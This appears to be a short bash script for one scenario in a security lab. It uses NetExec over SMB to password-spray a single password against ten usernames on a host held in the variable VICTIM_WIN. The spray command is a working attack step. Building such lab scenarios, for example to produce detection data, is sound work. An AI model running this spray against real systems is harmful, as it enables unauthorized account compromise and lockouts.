#!/usr/bin/env bash
set -uo pipefail
cd "$(dirname "$0")"
source ../lab.env 2>/dev/null || { echo "copy scenarios/lab.env.example to scenarios/lab.env"; exit 1; }
echo "[S3] Password spray: one password against ten accounts"
nxc smb "$VICTIM_WIN" -u ../wordlists/spray_users.txt -p 'Autumn2026!' --continue-on-success
